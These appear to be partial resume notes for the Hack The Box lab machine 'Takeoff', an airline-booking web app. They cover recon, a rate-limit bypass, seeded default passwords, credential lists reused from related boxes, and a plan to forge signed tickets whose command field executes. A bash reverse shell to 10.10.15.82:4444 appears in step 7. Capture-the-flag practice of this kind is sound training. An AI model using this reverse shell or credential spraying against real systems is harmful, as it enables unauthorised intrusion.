# HTB Takeoff (10.129.21.202) — Partial Walkthrough / Resume Notes

> Status: **No flags obtained yet.** The target became unreachable (ICMP Destination Host Unreachable, ports 22/80 filtered) after heavy login brute-forcing. The instance likely crashed or was reset. Reset the machine in HTB and confirm the IP (normally still 10.129.21.202) before continuing.

## 1. Recon

```
nmap -n -Pn -sC -sV -p- --min-rate 2000 10.129.21.202
```

Open ports:

- `22/tcp` OpenSSH 10.0p2 Debian 13
- `80/tcp` nginx reverse proxy -> Go Echo application

HTTP title: **Book a Seat, See the World - HTB Airways Booking**
Header: `X-Powered-By: Echo`
JWT issuer: `takeoff.htb`

The app is a Go + templ + htmx airline booking site (CSS comment:
`/* HTB Airways - Go + templ + htmx */`).

## 2. Application map

Public:

- `/sign-in`, `/sign-up`
- `/search`, `/search/results?origin=&destination=&date=&passengers=&class=`
- `/schedules/<id>` (seat map; booking form)
- `/airports/<code>`, `/cities/<code>`, `/boards`

Authenticated (JWT `session_token` cookie, HS256):

- `/dashboard`, `/profile`, `/payment-cards`, `/trips`, `/trips/<PNR>`
- `/book/start` -> `/book/<PNR>/passengers` -> `/book/<PNR>/payment` -> `/book/<PNR>/confirmation`
- `/tickets/<PNR>/download` (PDF), `/tickets/<PNR>/notes`
- `/bookings/<PNR>/refund`
- `/check-in`
- `/notifications`, `/notifications/<id>/view`
- `/partials/*` HTMX fragments

Unauthenticated:

- `POST /api/check-in` — accepts a QR, returns decoded ticket data
- `POST /api/check-in/reset/<token>` — resets a ticket's check-in status

## 3. Account/auth observations

- Registration validates email strictly (only alnum + `._%+-`); no shell metacharacters.
- JWT payload: `{"user_id":<id>,"exp":...,"iat":...,"iss":"takeoff.htb"}`
- Login is rate-limited, but the limiter keys on the client IP and can be bypassed with a rotating `X-Forwarded-For`.
- No account lockout observed after 500 failed attempts on a known account.
- Seed/test accounts discovered with default password **`Password123`**:
  - `support@htb.local`, `staff@htb.local`, `ops@htb.local` (profile name `T`, normal "Rider" role; no admin links found)
  - `support@takeoff.htb`, `staff@takeoff.htb`, `ops@takeoff.htb` also accept `Password123`
- `admin@example.com`, `admin@htb.com`, `admin@hackthebox.com`, `admin@airways.com`,
  `admin@htbairways.com`, `admin@takeoff.com`, `admin@flights.htb`,
  `admin@booking.htb`, `admin@htb.htb` are reserved/denylisted; a registration
  attempt can create a normal account despite returning “Unable to create”.
  These accounts are **not** admin by email in the current instance.
- `alice@takeoff.htb` appears to be a pre-existing real user (reserved against
  registration) and is the most likely intended low-privilege user. Its password
  was not `Password123`, `alice`, `Alice123!`, `wonderland`, or common rockyou
  top entries. It may be the SSH user `alice`.

## 4. Booking / ticket internals

Ticket QR (`qr_data` hidden field, also embedded in the PDF) is:

```
base64(
  gob( *gob.VerifyTicketAuthenticity{ Data: []byte(json) } )
  || HMAC-SHA256(key, gob_bytes)   // 32-byte trailer
)
```

The MAC covers the raw gob bytes (excluding the 32-byte trailer). Tampering with
the JSON (e.g. passenger or `NotifyCmd`) causes:

```
{"error":"HMAC verification failed: invalid signature","status":"invalid_signature"}
```

Decoded JSON example:

```json
{"PNR":"4JTWP6","Token":"47d70f7f4150388b41d24e4e46a73c24","Seat":"1A",
 "Passenger":"Test User",
 "NotifyCmd":"check-in-notify --pnr 4JTWP6 --email test@example.com"}
```

`POST /api/check-in` (unauthenticated) verifies the HMAC **before** executing
the signed `NotifyCmd`. If the HMAC key can be recovered or a signing oracle
found, this is command execution as the web user.

Other tested injection points (`gate`, refund reason, notes, passenger name,
cardholder name, newsletter email, profile name/phone/address, reset token,
ticket PNR) did **not** execute shell commands (time/callback/file-write tests).

## 5. Check-in reset flaw

`POST /api/check-in/reset/<token>` requires a session but does not validate that
the token exists/belongs to the user (random tokens return success). No SQLi or
command injection found. It only resets check-in status; not directly useful for
data disclosure.

## 6. Negative results

- SQLi: search, login, profile, PNR lookup, reset token — no injection found
  (sqlmap/manual time-based tests).
- LFI/path traversal: `/static`, ticket download, city/airport template lookup,
  double-encoded traversal — no file read.
- SSRF: `next`, city/airport codes, newsletter — none.
- XSS: profile/notes/passenger fields are HTML-escaped in pages; no admin bot found.
- Mass assignment: profile id/user_id, passenger JSON, payment extra fields,
  sign-up role/id — ignored or rejected.
- Hidden API/staff/admin routes: `/api/*`, `/partials/*`, `/admin`, `/staff`,
  `/users`, `/internal`, etc. — only known routes.
- HMAC/JWT secrets were not in rockyou (plain or best64 rules), app-themed/leet
  candidates, short masks up to 6 lowercase/8 digits/4 all-char, or an 8-hex
  JWT mask. They are likely random or stored in the app config/env.

## 7. Resume plan after reset

1. **Do not mass-register accounts** (it pollutes the DB and may have blocked
   seeded admin accounts). Create one normal user only.
2. Before registering any reserved address, try the known seed default:
   - `support@htb.local` / `staff@htb.local` / `ops@htb.local` : `Password123`
   - `support@takeoff.htb` / `staff@takeoff.htb` / `ops@takeoff.htb` : `Password123`
   - `admin@example.com`, `admin@htb.com`, etc. : `Password123` (fresh instance
     may have a real seeded admin; on the polluted instance these were normal
     accounts).
3. Check `/admin`, `/staff`, `/users`, `/bookings`, `/tickets`, `/all-*` with any
   staff session; look for an admin/staff panel or all-user data. If found, look
   for the ticket HMAC key/JWT secret, or ability to edit a ticket's email.
4. Try `alice@takeoff.htb` and SSH `alice@10.129.21.202` with the seed password
   style (`Password123`, `Alice123!`, `Alice2026!`, `Wonderland123!`, etc.).
5. If the HMAC key is found (env/config/admin panel), forge a ticket:
   - Build the gob with a package named `gob`:

```go
package gob

type VerifyTicketAuthenticity struct {
    Data []byte
}
```

   - Encode with `encoding/gob`; HMAC-SHA256 the encoded bytes; append the
     signature; base64.StdEncoding.EncodeToString.
   - Set `Data` JSON with a `NotifyCmd` reverse shell, e.g.
     `bash -c 'bash -i >& /dev/tcp/10.10.15.82/4444 0>&1'`.
   - `POST /api/check-in` with `qr_data=<base64>` and `gate=WEB` — no session
     required. This should execute the command as the web user.
6. If the JWT secret is found instead, forge `user_id: 1` to act as the seeded
   Alice/admin and read their profile/trips/notes for credentials or the flag.

## 8. HTB Airways series credential lead (from the workspace Layover notes)

The workspace contains a prior **HTB — Layover** report (`layover_report.md`) for
the same fictional **HTB Airways** universe. The box series may reuse characters
or passwords. On the fresh Takeoff instance, try these **before** any brute
forcing:

- Web users: `aporter@takeoff.htb`, `alice@takeoff.htb`, `aporter@htb.local`
  - `Skyp0rt_Relay!26` (Layover `aporter` SSH/user password)
  - `Fl1ghtDeck2026!` (Layover portal `jenny`)
  - `Contractor2026!` (Layover jumpbox `contractor`)
  - `K!0sk2026#` (Touch `KioskUser`)
  - `HTB@irw4ys_DB!2026` (Touch MySQL root)
  - `K!0sk_R3pl1ca#DB`, `CraftDB_pw_2026`
  - `Password123` (Takeoff seeded staff default)
- SSH users: `aporter`, `alice`, `support`, `staff`, `ops`, `t`
  - same series list above plus `Password123`
- Takeoff seeded staff web logins (confirmed on this instance before the crash):
  - `support@htb.local`, `staff@htb.local`, `ops@htb.local` : `Password123`
  - `support@takeoff.htb`, `staff@takeoff.htb`, `ops@takeoff.htb` : `Password123`

If `aporter`/`alice` logs in, check `/profile`, `/trips`, notes, payment cards,
and SSH; then look for the HMAC/JWT key in the app config or admin view.

## 9. Artifacts / commands

Local working directory (this machine): `/tmp/opencode/htb/`

Useful files:

- `nmap_full.txt`, `nmap2.txt` — scans
- `qr_orig.txt`, `qr_*.txt` — captured/tampered QR payloads
- `ticket2.pdf`, `qr-000.png` — ticket + decoded QR
- `http.log`, `smtp.log` — callback listeners
- `brute_*.py`, `spray_staff.py` — credential testing scripts
- `ticket_hmac_raw.txt` — hashcat input for the ticket MAC
- `jwt.txt` — session JWT for offline analysis

Decode a QR:

```bash
python3 - <<'EOF'
import base64
raw=base64.b64decode(open('qr_orig.txt').read().strip())
i=raw.find(b'{"PNR"'); j=raw.find(b'}',i)
print(raw[i:j+1].decode())
print('sig',raw[-32:].hex())
EOF
```

## 9. Current blocker

Target `10.129.21.202` stopped responding (host unreachable, 22/80 filtered)
after heavy login brute-forcing. VPN gateway `10.10.14.1` is reachable; only the
target is down. Reset the HTB machine, then continue from step 7 above.
